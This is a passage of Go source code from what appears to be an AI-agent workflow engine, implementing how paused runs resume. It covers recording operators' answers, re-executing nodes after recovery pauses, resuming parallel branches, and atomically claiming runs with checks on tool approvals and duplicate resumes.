			if allow && answers[permission.ApprovalInteractionKey] != exactClaim.InteractionID {
				return e.failClaimedApproval(rs, humanNodeID, *exactClaim, errors.New("approval does not match the pending interaction"))
			}
			if allow && !always {
				tool, _, _, valid := permission.ParseMarker(ni.Questions[permission.InteractionMarkerKey])
				if !valid {
					return e.failClaimedApproval(rs, humanNodeID, *exactClaim, errors.New("exact approval has no valid permission marker"))
				}
				spender := store.AsToolApprovalSpender(e.store)
				resumeCtx = model.WithExactClawApproval(ctx, r.ID, humanNodeID, tool, ni.PermissionInput, func(callCtx context.Context) (bool, error) {
					won, err := spender.SpendToolApproval(callCtx, r.ID, *exactClaim)
					if !won && err == nil {
						return false, fmt.Errorf("%w: approval claim is no longer spendable", ErrResumeSuperseded)
					}
					return won, err
				})
			}
		}
		if r.ResumePauseHandoff != nil {
			rs.delegateHandoffCheckpoint = cp
			rs.delegateHandoffRun = r
			if rs.retrySessionCosts == nil {
				rs.retrySessionCosts = make(map[string]map[retrySessionCostKey]float64)
			}
			readings := make(map[retrySessionCostKey]float64)
			for _, reading := range cp.ResumePauseCostReadings {
				readings[retrySessionCostKey{backend: reading.Backend, session: reading.Session}] = reading.USD
			}
			rs.retrySessionCosts[humanNodeID] = readings
		}
		// The resume is this re-invocation's exit, as execLoop is for one the
		// loop drives: a refusal the booking returned raw ends the run here.
		loopErr := e.settleSpendRefusal(rs, humanNodeID, e.reInvokeBackend(resumeCtx, rs, humanNodeID, node, ni, answers, 0, exactClaim))
		e.evictRunSessions(runID, loopErr)
		// A delegate-pause resume drives the rest of the graph to a terminal
		// node here, so it needs the SAME worktree finalization the normal
		// edge-select path below performs — otherwise a `worktree: auto` run
		// that paused on an agent/judge ask_user finishes with its commits
		// reachable only via reflog (GC-eligible), the exact F-RT-1 failure
		// finalizeOnExit exists to prevent.
		if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
			e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
		}
		return loopErr
	}

	// CLOSE the stop window for the node that was waiting, before any
	// further execution. The plain human pause reaches neither of the
	// other two closers: the answers become the node's output and control
	// goes straight to the NEXT node, whose own `pre:` boundary is a
	// first one and is therefore captured as `pre:`, not `resume:`.
	//
	// Without this the whole parked window — every file the operator
	// wrote while the run waited for them — is diffed as if it were
	// execution, lands in the scope, and is deleted by a later rewind.
	// Silently, since the bank and the last boundary agree on those
	// files. `interaction: human` is the DEFAULT for a human node and the
	// review gate resumes the same way, so this is the common case, not
	// an edge one.
	e.markPreNodeBoundary(rs, humanNodeID)

	// Select edge from the human node to find the next node.
	nextNodeID, err := e.selectEdgeRS(rs, humanNodeID, nodeOutput)
	if err != nil {
		if herr := e.finishHandoffOnPendingEdges(rs, r, humanNodeID); herr != nil {
			return herr
		}
		return e.failRunErrWithCheckpoint(rs, humanNodeID, err)
	}

	if r.ResumePauseHandoff != nil {
		finishCtx, finishDone := outlastStop(ctx)
		err := e.finishResumePauseHandoff(finishCtx, r, buildCheckpoint(rs, nextNodeID))
		finishDone()
		if err != nil {
			return err
		}
	}
	loopErr := e.execLoop(ctx, rs, nextNodeID)
	e.evictRunSessions(runID, loopErr)
	// Resumed worktree runs need the same persistent-branch + FF step
	// fresh launches get; without this the GC guard never lands and
	// commits are reachable only via reflog. See F-RT-1.
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// resumeFromRecoveryPause continues a run the recovery dispatcher parked on a
// FAILED node (RecoveryPauseForHuman: an auth rotation, a budget bump, a
// rate-limit reset). The operator's answer is an acknowledgement that the
// cause is addressed — it is recorded on the interaction for the audit
// trail, then the node RE-EXECUTES from its own dispatch, exactly as a
// failed_resumable resume would restart it. It never becomes the node's
// output: the pause's question promises a retry, and a gate downstream
// cannot tell "the agent changed nothing" from "the agent never ran".
//
// The restored NodeAttempts keep the dispatcher's per-(node, code) budget
// counting across the pause, so a second identical failure is judged as
// the second attempt, not a fresh first one.
func (e *Engine) resumeFromRecoveryPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any, artifactState *resumeArtifactState) (resultErr error) {
	runID := r.ID
	nodeID := cp.NodeID
	if _, ok := e.workflow.Nodes[nodeID]; !ok {
		return &RuntimeError{Code: ErrCodeNodeNotFound, NodeID: nodeID, Message: fmt.Sprintf("runtime: recovery-paused node %q not found in workflow", nodeID)}
	}
	resumeData := map[string]any{
		"resumed_from": "recovery_pause",
		"restart_node": nodeID,
	}
	if cp.RecoveryCode != "" {
		resumeData["recovery_code"] = cp.RecoveryCode
	}
	// A delivery's resume claims before it writes (claimsFirst), its
	// refusals read first.
	claimFirst := e.claimsFirst(r)
	if claimFirst {
		if _, err := e.loadPauseInteraction(ctx, r, cp); err != nil {
			return err
		}
		if err := e.claimPause(ctx, r, cp, resumeData); err != nil {
			return err
		}
	}
	// The effective answers are deliberately unused here: a recovery
	// pause's acknowledgement is an audit trail on the interaction, never
	// the failed node's output — the node re-executes from its own
	// dispatch below.
	if _, err := e.recordHumanAnswers(ctx, r, cp, answers); err != nil {
		return err
	}
	if !claimFirst {
		if err := e.claimPause(ctx, r, cp, resumeData); err != nil {
			return err
		}
	}
	if err := e.finishResumePauseHandoff(ctx, r, nil); err != nil {
		return err
	}
	// A budget pause resumed without a raised cap would re-run the node
	// straight into the same wall; the same pre-flight the failure path
	// applies refuses it with the real cause instead.
	if err := e.failSpentBudgetBeforeResume(ctx, r); err != nil {
		return err
	}
	// The node's own output slot stays empty: it produced nothing.
	outputs := copyOutputs(cp.Outputs)
	if outputs == nil {
		outputs = make(map[string]map[string]any)
	}
	artifactVersions := cloneMap(cp.ArtifactVersions)
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	artifactState = cloneResumeArtifactState(artifactState)
	artifactRevisions := artifactState.revisions
	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	rs, sandboxCleanup, rbErr := e.resumeRebuildState(ctx, r, cp, outputs, artifactVersions, artifactRevisions, artifactState.owners, artifactState.artifacts)
	if rbErr != nil {
		return rbErr
	}
	defer sandboxCleanup()
	defer func() { resultErr = carryRunState(rs, nodeID, resultErr) }()
	rs.ctx = ctx
	// The re-execution replays the restart pin the pause kept, as a failure
	// resume would.
	pinBackendRehydration(rs, cp)
	if e.logger != nil {
		e.logger.Info("resume %s: recovery pause on node %q (%s) acknowledged — re-executing the node", runID, nodeID, cp.RecoveryCode)
	}

	loopErr := e.execLoop(ctx, rs, nodeID)
	e.evictRunSessions(runID, loopErr)
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// resumeParallelPause answers a human node owned by one fan-out branch, then
// restarts at the router. The durable branch cursors make completed siblings
// return immediately and the answered branch consumes ResumeAnswers exactly
// once before continuing with its private loop counters.
func (e *Engine) resumeParallelPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any, artifactState *resumeArtifactState) (resultErr error) {
	runID := r.ID
	humanNodeID := cp.Parallel.PendingNodeID
	branchID := cp.Parallel.PendingBranchID
	answers, coerceErr := e.coerceAnswersToSchema(ctx, runID, humanNodeID, answers)
	if coerceErr != nil {
		return coerceErr
	}
	e.seedRepoRootForResume(r)
	e.resolveFileAnswers(ctx, runID, answers)

	answerCP := *cp
	answerCP.NodeID = humanNodeID
	// A delivery's resume claims before it writes (claimsFirst), its
	// refusals read first — the branch's included, on a copy.
	claimFirst := e.claimsFirst(r)
	// The branch's answer is recorded for the run its claim took, on the
	// interaction and on the branch's cursor, whatever stops the resume.
	recordCtx, recordDone := ctx, func() {}
	if claimFirst {
		recordCtx, recordDone = outlastStop(ctx)
	}
	defer recordDone()
	if claimFirst {
		if _, err := e.loadPauseInteraction(ctx, r, &answerCP); err != nil {
			return err
		}
		if err := newParallelExecutionState(cp.Parallel).setResumeAnswers(branchID, answers); err != nil {
			return err
		}
		if err := e.claimPause(ctx, r, cp, nil); err != nil {
			if !e.resumeClaimLanded || !contextStopped(ctx, err) {
				return err
			}
			// Stopped once the claim had taken the run: the answer is recorded
			// all the same, then the stop is the claim's.
			if _, rerr := e.recordBranchAnswer(recordCtx, r, cp, &answerCP, answers, true); terminationRefusal(rerr) {
				return rerr
			} else if rerr != nil && e.logger != nil {
				e.logger.Warn("runtime: run %q stopped as it was claimed, and the answer given to %q could not be recorded — give it again: %v", runID, humanNodeID, rerr)
			}
			return err
		}
	}
	persisted, err := e.recordBranchAnswer(recordCtx, r, cp, &answerCP, answers, claimFirst)
	if err != nil {
		return err
	}
	if !claimFirst {
		if err := e.claimPause(ctx, r, persisted, nil); err != nil {
			return err
		}
	}

	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	outputs := copyOutputs(persisted.Outputs)
	if outputs == nil {
		outputs = make(map[string]map[string]any)
	}
	artifactVersions := cloneMap(persisted.ArtifactVersions)
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	artifactState = cloneResumeArtifactState(artifactState)
	artifactRevisions := artifactState.revisions
	rs, sandboxCleanup, err := e.resumeRebuildState(ctx, r, persisted, outputs, artifactVersions, artifactRevisions, artifactState.owners, artifactState.artifacts)
	if err != nil {
		return err
	}
	defer sandboxCleanup()
	defer func() { resultErr = carryRunState(rs, persisted.Parallel.RouterNodeID, resultErr) }()
	rs.ctx = ctx

	loopErr := e.execLoop(ctx, rs, persisted.Parallel.RouterNodeID)
	e.evictRunSessions(runID, loopErr)
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// recordBranchAnswer records the answer a fan-out branch's gate received — the
// caller's, or with none the one a previous attempt recorded (Rcc9dd7) — on its
// interaction and on the branch's cursor, and returns the checkpoint that
// carries it.
func (e *Engine) recordBranchAnswer(ctx context.Context, r *store.Run, cp, answerCP *store.Checkpoint, answers map[string]any, claimed bool) (*store.Checkpoint, error) {
	answers, err := e.recordHumanAnswers(ctx, r, answerCP, answers)
	if err != nil {
		return nil, err
	}
	// Re-resolve stored file descriptors on THIS engine — same rationale
	// as the single-pause path.
	e.resolveFileAnswers(ctx, r.ID, answers)

	parallel := newParallelExecutionState(cp.Parallel)
	if err := parallel.setResumeAnswers(cp.Parallel.PendingBranchID, answers); err != nil {
		return nil, err
	}
	persisted := *cp
	persisted.Parallel = parallel.snapshot()
	switch {
	case r.ResumePauseHandoff != nil:
		persisted.InteractionID = ""
		persisted.InteractionQuestions = nil
		err = e.finishResumePauseHandoff(ctx, r, &persisted)
	case claimed:
		// The run is this engine's since the claim: the consumed answer goes
		// on its checkpoint, never in a pause — which would put back a status
		// a newer attempt may hold by now.
		err = e.saveClaimedCheckpoint(ctx, r, &persisted, "could not persist the branch's consumed answer — a crash before the branch's next boundary asks its question again")
	default:
		// Persist the consumed answer while the run is still paused. If the
		// process dies immediately after the subsequent claim, orphan recovery
		// still resumes the exact branch instead of asking the question again.
		if err = e.store.PauseRun(ctx, r.ID, &persisted); err != nil {
			err = fmt.Errorf("runtime: persist parallel resume answer: %w", err)
		}
	}
	if err != nil {
		return nil, err
	}
	return &persisted, nil
}

func cloneResumeInputs(src map[string]any) map[string]any {
	if src == nil {
		return nil
	}
	dst := make(map[string]any, len(src))
	for key, value := range src {
		dst[key] = value
	}
	return dst
}

// recordHumanAnswers loads the pending interaction (falling back to the
// checkpoint's embedded questions if the on-disk file is missing), stamps
// the operator's answers + AnsweredAt, writes the interaction back, and
// emits human_answers_recorded. Shared resumeFromPause helper.
// recordHumanAnswers records the caller's answers on the pause
// interaction and returns the EFFECTIVE answer map the pause path must
// seed the human node with: the caller's map when one was supplied,
// otherwise the answers already stored on the interaction. A resume that
// records answers and then fails before the claim (materializeHumanArtifact,
// the sandbox start) leaves them parked on disk with the run still
// paused_waiting_human; a retry that ships none must continue on the
// operator's recorded decision, not cross the gate on an empty seed
// (Rcc9dd7).
func (e *Engine) recordHumanAnswers(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any) (map[string]any, error) {
	runID := r.ID
	interaction, err := e.loadPauseInteraction(ctx, r, cp)
	if err != nil {
		return nil, err
	}
	// Preserve prior answers when the current resume passes none: a
	// recovery-pause resume of a failed run whose previous attempt had
	// already recorded answers (the sandbox-start failure of #1435, for
	// instance — recordHumanAnswers ran before startSandbox blew up)
	// must not silently wipe them by writing an empty answers map on
	// top. Empty here means "no new answers supplied"; a caller that
	// wants to overwrite ships the new map explicitly. The stored map is
	// what the caller seeds with — see the return contract above.
	if len(answers) == 0 && (len(interaction.Answers) > 0 || (r.ResumePauseHandoff != nil && interaction.AnsweredAt != nil)) {
		return cloneResumeInputs(interaction.Answers), nil
	}
	now := time.Now().UTC()
	interaction.AnsweredAt = &now
	interaction.Answers = answers
	if err := e.store.WriteInteraction(ctx, interaction); err != nil {
		return nil, fmt.Errorf("runtime: write answered interaction: %w", err)
	}
	return answers, e.emit(ctx, runID, store.EventHumanAnswersRecorded, cp.NodeID, answersEventData(e.scrubForEvent, cp.InteractionID, answers))
}

// loadPauseInteraction is the interaction a pause path records its answers
// on: the stored one, or — the file gone — one rebuilt from the questions the
// checkpoint embeds. Neither is a refusal, before anything is written.
func (e *Engine) loadPauseInteraction(ctx context.Context, r *store.Run, cp *store.Checkpoint) (*store.Interaction, error) {
	interaction, err := e.store.LoadInteraction(ctx, r.ID, cp.InteractionID)
	if err == nil {
		return interaction, nil
	}
	if cp.InteractionQuestions == nil {
		return nil, fmt.Errorf("runtime: load interaction for resume: %w", err)
	}
	return &store.Interaction{
		ID:          cp.InteractionID,
		RunID:       r.ID,
		NodeID:      cp.NodeID,
		RequestedAt: r.UpdatedAt,
		Questions:   cp.InteractionQuestions,
	}, nil
}

// refuseMissingHumanNode is the refusal of a pause whose human node the
// resumed workflow no longer has (materializeHumanArtifact's).
func (e *Engine) refuseMissingHumanNode(humanNodeID string) error {
	if _, ok := e.workflow.Nodes[humanNodeID]; ok {
		return nil
	}
	return &RuntimeError{Code: ErrCodeNodeNotFound, NodeID: humanNodeID, Message: fmt.Sprintf("runtime: human node %q not found in workflow", humanNodeID)}
}

// materializeHumanArtifact persists the human node's answers as a versioned
// artifact (when the node has a publish key), emits node_finished, and
// returns the bumped artifactVersions map. Initializes a fresh map when the
// checkpoint deserialised with a nil/omitted versions field. The
// artifact_written emit is best-effort: the artifact is durably written, so
// emit failures are logged rather than propagated to keep the resume path
// from aborting on observability hiccups.
func (e *Engine) materializeHumanArtifact(ctx context.Context, runID, humanNodeID string, answers map[string]any, artifactVersions map[string]int, outputs, artifacts map[string]map[string]any, artifactRevisions map[string]store.ArtifactRevisionRef, cp *store.Checkpoint) (map[string]int, error) {
	if err := e.refuseMissingHumanNode(humanNodeID); err != nil {
		return nil, err
	}
	humanNode := e.workflow.Nodes[humanNodeID]
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	if artifactRevisions == nil {
		artifactRevisions = make(map[string]store.ArtifactRevisionRef)
	}
	if cp == nil {
		cp = &store.Checkpoint{}
	}
	// The contract is computed from a state built BY HAND here, and the
	// artifact refs it records now depend on how the settled floor RESOLVES
	// — a conflict between two alternatives is decided on values, not on
	// edge identities alone. So this state has to carry the same namespaces
	// the node's input was built from, or the two callers of
	// settledFloorMappings hand it different worlds and it answers them
	// differently: two mappings disagreeing only through `{{vars.x}}` would
	// read nil == nil here, agree, and record as REQUIRED an artifact the
	// collector never consumed — which a later resume can refuse over.
	// Sharing a function is not sharing an answer; both callers now read the
	// same checkpoint.
	values, err := runValueContract(ctx, runID)
	if err != nil {
		return nil, err
	}
	contractState := &runState{
		values:  values,
		outputs: outputs, artifacts: artifacts, artifactVersions: artifactVersions,
		artifactRevisions:  artifactRevisions,
		selectedIncoming:   cloneIncoming(cp.SelectedIncoming),
		settledIncoming:    cloneIncoming(cp.SettledIncoming),
		vars:               cp.Vars,
		loopCounters:       cp.LoopCounters,
		loopPreviousOutput: cp.LoopPreviousOutput,
		loopCurrentOutput:  cp.LoopCurrentOutput,
	}
	if pub := nodePublish(humanNode); pub != "" {
		version := artifactVersions[humanNodeID]
		artifact := &store.Artifact{
			RunID:    runID,
			NodeID:   humanNodeID,
			Version:  version,
			Data:     answers,
			Contract: e.artifactContractFor(humanNodeID, humanNode, version, contractState),
		}
		if err := e.store.WriteArtifact(ctx, artifact); err != nil {
			return nil, fmt.Errorf("runtime: write human artifact: %w", err)
		}
		artifactVersions[humanNodeID] = version + 1
		artifacts[pub] = answers
		artifactRevisions[pub] = store.ArtifactRevisionRef{NodeID: humanNodeID, Version: version, ContractLogicalRef: pub}
		// The artifact itself is durably written; the event is
		// observational. Best-effort emit — log the failure so the
		// observability gap is visible rather than swallowing it
		// entirely on the resume path.
		if err := e.emit(ctx, runID, store.EventArtifactWritten, humanNodeID, map[string]any{
			"publish": pub,
			"version": version,
		}); err != nil && e.logger != nil {
			e.logger.Warn("runtime: resume: failed to emit artifact_written for human node %q version %d: %v", humanNodeID, version, err)
		}
	}

	// Mark the paused node as finished — by its answer, on the engine: an
	// agent that paused through ask_user does not run again in a sandbox
	// here, so this finish does not age the run's scratch bank.
	if err := e.emit(ctx, runID, store.EventNodeFinished, humanNodeID, map[string]any{nodeFinishedAnswered: true}); err != nil {
		return nil, err
	}
	return artifactVersions, nil
}

// claimsFirst reports that the pause path claims the run before it writes
// anything: a delivery's resume (WithQueuedAttempt), and any queued run.
// Every write of the path — the answers, the gate's artifact, its node's
// finish, a branch's consumed answer — then lands only for the attempt that
// holds the run, and the run never passes back through paused_waiting_human,
// where a plain resume would queue a newer attempt under those writes. A
// correction entry, a durable handoff or a quota restatement also needs the
// claim before any answer is recorded, and so does the correction of a gate
// that finished with its edges pending: the claim retires that crossing
// (claimForResume), so none of the older answer outlives the one recorded over
// it. Other in-process resumes keep the path's order: their writes, then their
// claim.
func (e *Engine) claimsFirst(r *store.Run) bool {
	return e.correctionProtocolCapable() || (r.Checkpoint != nil && r.Checkpoint.EdgesPending) || r.ResumePauseHandoff != nil || r.Status == store.RunStatusQueued ||
		!e.queuedAttempt.IsZero() || !e.resumeCodemodeQueuedAt.IsZero() || e.resumeCodemodeQuota != (store.CodemodeScratchLimits{}) ||
		// A claim guard judges the status the run is read in: a path that
		// wrote first would move it (failed_resumable to
		// paused_waiting_human) before the guard sees it.
		e.resumeClaimGuard != nil
}

// claimPause is the claim of every pause path. Claiming first
// (claimsFirst), it claims from the very status the run was read in — a
// queued run for this delivery's attempt only — never from one the run
// moved to since; after its writes, from paused_waiting_human.
func (e *Engine) claimPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, data map[string]any) error {
	if e.claimsFirst(r) {
		return e.claimForResume(ctx, r, cp, data, r.Status)
	}
	return e.claimForResume(ctx, r, cp, data, store.RunStatusPausedWaitingHuman)
}

// saveAnsweredGate records the claimed run's gate as finished, with the answer
// that is its output and the artifact it published: from here on a stop, a
// sandbox that does not start or a crash leaves only its edges to choose. A
// write the store refuses is said and the resume goes on — the gate then
// replays its recorded answer — unless the run is no longer this engine's.
func (e *Engine) saveAnsweredGate(ctx context.Context, r *store.Run, outputs map[string]map[string]any, versions map[string]int, revisions map[string]store.ArtifactRevisionRef, owners map[string]string, artifacts map[string]map[string]any) error {
	answered := *r.Checkpoint
	answered.EdgesPending = true
	answered.Outputs, answered.ArtifactVersions = copyOutputs(outputs), cloneMap(versions)
	answered.Artifacts, answered.ArtifactOwners, answered.ArtifactRevisions = snapshotArtifactState(artifacts, owners, revisions, outputs)
	answered.ArtifactsKnown, answered.ArtifactRevisionsKnown = true, true
	saveCtx, saveDone := outlastStop(ctx)
	defer saveDone()
	err := e.saveOwnedCheckpoint(saveCtx, r.ID, &answered)
	if terminationRefusal(err) {
		return err
	}
	if err != nil && e.logger != nil {
		e.logger.Warn("runtime: run %q: checkpoint the answered gate %q: %v — a stop before its edge is chosen replays its answer", r.ID, answered.NodeID, err)
	}
	// The setup's own park writes back r's checkpoint.
	r.Checkpoint = &answered
	return nil
}

// claimForResume atomically claims a run for resume via a compare-and-set
// on the run status, consumes the pause pointer, then emits run_resumed
// carrying data — the recovery-pause resume stamps {resumed_from,
// restart_node, recovery_code} the way the failure path stamps
// {resumed_from, restart_node}, so the trace names the retry; nil data
// keeps the plain human-pause shape. Returns a clear error when the CAS
// rejects the transition — typically a second concurrent resume racing the
// first, which we refuse rather than spawn a duplicate execution clobbering
// run.json. Through claimPause, the single choke point for BOTH human-pause
// resume paths (single-shot answers and the review gate) — a claim without
// the consumption reopens the stale-pointer window on that path alone.
// Every claim accepts `queued` besides the statuses it names: the cloud
// publisher flips the run to queued before the message reaches a runner;
// the CAS still serializes concurrent claims. The failed-resumable path
// claims via claimForFailureResume because it carries resume-data on the
// emit (its checkpoint holds no pause pointer: failure boundaries never set
// one, and a pause's pointer was consumed by the resume that used it).
func (e *Engine) claimForResume(ctx context.Context, r *store.Run, cp *store.Checkpoint, data map[string]any, allowed ...store.RunStatus) error {
	if e.expectedResumeStatus != "" {
		if e.expectedResumeStatus == store.RunStatusCancelled {
			return fmt.Errorf("runtime: durable resume refuses cancelled run %q", r.ID)
		}
		allowed = []store.RunStatus{e.expectedResumeStatus}
	} else if !slices.Contains(allowed, store.RunStatusQueued) {
		allowed = append(slices.Clone(allowed), store.RunStatusQueued)
	}
	claimed, claimErr := e.casResumeClaim(ctx, r, allowed, e.pauseHandoffForClaim(r, cp))
	if claimErr != nil {
		return fmt.Errorf("runtime: claim run for resume: %w", claimErr)
	}
	if !claimed {
		return e.lostQueuedMove(ctx, r.ID, fmt.Errorf("runtime: run %q is already being executed (status no longer paused); refusing duplicate resume", r.ID))
	}
	// The answer this claim takes up decides the edges: a stop before they are
	// chosen leaves the gate to replay it, never the crossing left pending.
	cp.EdgesPending = false
	// The cause is read before the claim consumes the pause it closes.
	cause := answerCause(cp)
	if from, _ := data["resumed_from"].(string); from == "recovery_pause" {
		// A recovery pause waited for a human's decision: its time stays.
		cause = store.AttemptCause{Kind: store.AttemptResumedAfterFailure, NodeID: cause.NodeID, PausedAt: cause.PausedAt}
	}
	if r.ResumePauseHandoff != nil {
		e.activeResumePauseHandoff = r.ResumePauseHandoff.ID
		if err := e.consumePauseTime(ctx, r, cp); err != nil {
			return err
		}
	} else {
		if err := e.consumePausePointer(ctx, r, cp); err != nil {
			return err
		}
	}
	return e.markResumed(ctx, r.ID, data, cause)
}

// checkResumeClaim keeps every resume claim, including the separate exact
// tool approval CAS, behind the same delivery and capacity checks. A stale
// delivery must not exercise a guard on the newer attempt.
func (e *Engine) checkResumeClaim(ctx context.Context, run *store.Run) error {
	if err := e.supersededBy(run); err != nil {
		return err
	}
	if e.resumeClaimGuard != nil {
		return e.resumeClaimGuard(ctx, run)
	}
	return nil
}

// casResumeClaim is the compare-and-set of every resume claim: running from
// one of allowed. With a queued attempt (WithQueuedAttempt) a queued run is
// claimed only for that attempt, in the same atomic write — a run queued
// again since the delivery was published is not this engine's — while the
// other statuses allowed are claimed as always. A run read queued is
// claimed with queued alone allowed (claimPause, claimForFailureResume): a
// cancel or a sweep that moved it since is not undone by its claim.
func (e *Engine) casResumeClaim(ctx context.Context, run *store.Run, allowed []store.RunStatus, handoff ...*store.ResumePauseHandoff) (bool, error) {
	var pending *store.ResumePauseHandoff
	if len(handoff) != 0 {
		pending = handoff[0]
	}
	if err := e.checkResumeClaim(ctx, run); err != nil {
		return false, err
	}
	quota := e.resumeCodemodeQuota
	if run.ResumePauseHandoff != nil && quota == (store.CodemodeScratchLimits{}) {
		return e.casSpecializedResumeClaim(ctx, run, allowed, func(claimCtx context.Context, current *store.Run) (bool, error) {
			return e.reclaimResumePauseHandoff(claimCtx, current, pending)
		})
	}
	if quota != (store.CodemodeScratchLimits{}) || !e.resumeCodemodeQueuedAt.IsZero() {
		return e.casSpecializedResumeClaim(ctx, run, allowed, func(claimCtx context.Context, current *store.Run) (bool, error) {
			if quota != (store.CodemodeScratchLimits{}) && (current.Status == store.RunStatusQueued) != !e.resumeCodemodeQueuedAt.IsZero() {
				return false, nil
			}
			claim := store.CodemodeQuotaResumeClaim{
				ExpectedStatus: current.Status, ExpectedVersion: current.CASVersion,
				QueuedAt: e.resumeCodemodeQueuedAt, PauseHandoff: pending,
			}
			claimed, err := e.claimWithCodemodeQuota(claimCtx, current, claim, quota)
			if claimed && err == nil {
				e.resumeCodemodeQuota = store.CodemodeScratchLimits{}
				if pending != nil {
					current.ResumePauseHandoff = pending
				}
			}
			return claimed, err
		})
	}
	runID := run.ID
	if e.correctionProtocolCapable() {
		return e.acquireResumeEntry(ctx, runID, allowed)
	}
	if e.queuedAttempt.IsZero() || !slices.Contains(allowed, store.RunStatusQueued) {
		return e.landResumeClaim(e.store.UpdateRunStatusIf(ctx, runID, store.RunStatusRunning, "", allowed))
	}
	claimer := store.AsQueuedAttemptClaimer(e.store)
	if claimer == nil {
		return false, errors.New("this store cannot claim a queued run for one attempt")
	}
	if claimed, err := e.landResumeClaim(claimer.ClaimQueuedRunIfAttempt(ctx, runID, e.queuedAttempt)); err != nil || claimed {
		return claimed, err
	}
	others := slices.DeleteFunc(slices.Clone(allowed), func(s store.RunStatus) bool { return s == store.RunStatusQueued })
	if len(others) == 0 {
		return false, nil
	}
	return e.landResumeClaim(e.store.UpdateRunStatusIf(ctx, runID, store.RunStatusRunning, "", others))
}

// landResumeClaim notes that a resume claim's compare-and-set moved the run
// to running for this attempt, when claimed, and hands its arguments back
// unchanged. Every write that claims a run for a resume reports through it —
// the plain and per-attempt CAS here, the specialized ones
// (casSpecializedResumeClaim), the execution acquisition
// (acquireEntryExecution) — so a step that fails after the CAS, even inside
// the claim's own helper, leaves the note set: from then on a stop is this
// attempt's to record (recordResumeStop).
func (e *Engine) landResumeClaim(claimed bool, err error) (bool, error) {
	if claimed {
		e.resumeClaimLanded = true
	}
	return claimed, err
}

// casSpecializedResumeClaim gives the quota and handoff CAS the entry's
// execution fence. The CAS publishes the exact epoch that this invocation
// retains; a later load only verifies that grant, never supplies one.
func (e *Engine) casSpecializedResumeClaim(ctx context.Context, run *store.Run, allowed []store.RunStatus, claim func(context.Context, *store.Run) (bool, error)) (bool, error) {
	if !slices.Contains(allowed, run.Status) {
		return false, nil
	}
	if !e.correctionProtocolCapable() {
		return e.landResumeClaim(claim(ctx, run))
	}
	entry, _ := ctx.Value(correctionEntryKey{}).(*correctionEntry)
	if entry == nil {
		return false, errors.New("output correction: missing resume entry")
	}
	expected, err := entry.expected(run, e.queuedAttempt)
	if err != nil {
		return false, err
	}
	ledger := store.AsObservedExecutionStore(e.store)
	if ledger == nil {
		return false, errors.New("output correction: incomplete execution store")
	}
	if err := requireExecutionOutcomeCAS(e.store, run.ID); err != nil {
		return false, err
	}
	a := store.RunExecutionAuthority{RunID: run.ID, Epoch: store.NewExecutionEpoch()}
	claimCtx := store.WithResumeExecutionClaim(ctx, store.ResumeExecutionClaim{ExpectedEpoch: expected.Epoch, NextEpoch: a.Epoch})
	claimed, err := e.landResumeClaim(claim(claimCtx, run))
	if !claimed || err != nil {
		return claimed, err
	}
	if err := entry.acquired(&correctionExecution{runs: e.store, ledger: ledger, authority: a}); err != nil {
		return false, err
	}
	// A stop does not undo the claim: what it took is read, so that the claim
	// ends whole and the stop is the claimed attempt's.
	readCtx, readDone := outlastStop(ctx)
	defer readDone()
	bound, fresh, err := store.ObserveRun(readCtx, e.store, run.ID)
	if err != nil {
		return false, err
	}
	if !a.Matches(fresh) {
		return false, errCorrectionOwnershipLost
	}
	if err := e.prepareCorrectionAccounting(bound, fresh); err != nil {
		return false, err
	}
	if fresh.Checkpoint != nil {
		if run.Checkpoint == nil {
			run.Checkpoint = fresh.Checkpoint
		} else {
			copyCorrectionAccountingFields(run.Checkpoint, fresh.Checkpoint)
		}
	}
	return true, nil
}

// supersededBy is ErrResumeSuperseded for a queued run whose attempt is
// newer than the one this engine's delivery was published for
// (WithQueuedAttempt), nil otherwise.
func (e *Engine) supersededBy(r *store.Run) error {
	if r != nil && !e.resumeCodemodeQueuedAt.IsZero() && (r.QueuedAt == nil || !r.QueuedAt.Equal(e.resumeCodemodeQueuedAt)) {
		return fmt.Errorf("%w: run %q no longer has this quota publication's queued marker", ErrResumeSuperseded, r.ID)
	}
	if e.queuedAttempt.IsZero() || r == nil || r.Status != store.RunStatusQueued || r.QueuedAt == nil || !r.QueuedAt.After(e.queuedAttempt) {
		return nil
	}
	return fmt.Errorf("%w: run %q was queued at %s, this delivery was published at %s", ErrResumeSuperseded,
		r.ID, r.QueuedAt.UTC().Format(time.RFC3339Nano), e.queuedAttempt.UTC().Format(time.RFC3339Nano))
}

// lostQueuedMove is the error of a move out of queued that did not land:
// ErrResumeSuperseded when the run was queued again since the delivery was
// published, the caller's own error otherwise.
func (e *Engine) lostQueuedMove(ctx context.Context, runID string, otherwise error) error {
	if e.queuedAttempt.IsZero() {
		return otherwise
	}
	_, r, err := store.LoadRunWithValueFormat(ctx, e.store, runID)
	if err != nil {
		return errors.Join(otherwise, fmt.Errorf("re-reading the run to tell a newer attempt: %w", err))
	}
	if serr := e.supersededBy(r); serr != nil {
		return serr
	}
	return otherwise
}

// markResumed is the tail every resume claim shares once the CAS names
// this engine the owner: tell the caller the run is claimed
// (WithOnResumeClaimed), refresh the doc's effective-caps snapshot for
// the attempt about to run (the budget is re-resolved per attempt, and
// the platform ceiling is only known here — see stampEffectiveBudget),
// then emit run_resumed. One tail, so a second resume path cannot ship
// without the stamp the first one needs.
func (e *Engine) markResumed(ctx context.Context, runID string, data map[string]any, cause store.AttemptCause) error {
	if claimed := e.onResumeClaimed; claimed != nil {
		e.onResumeClaimed = nil
		claimed()
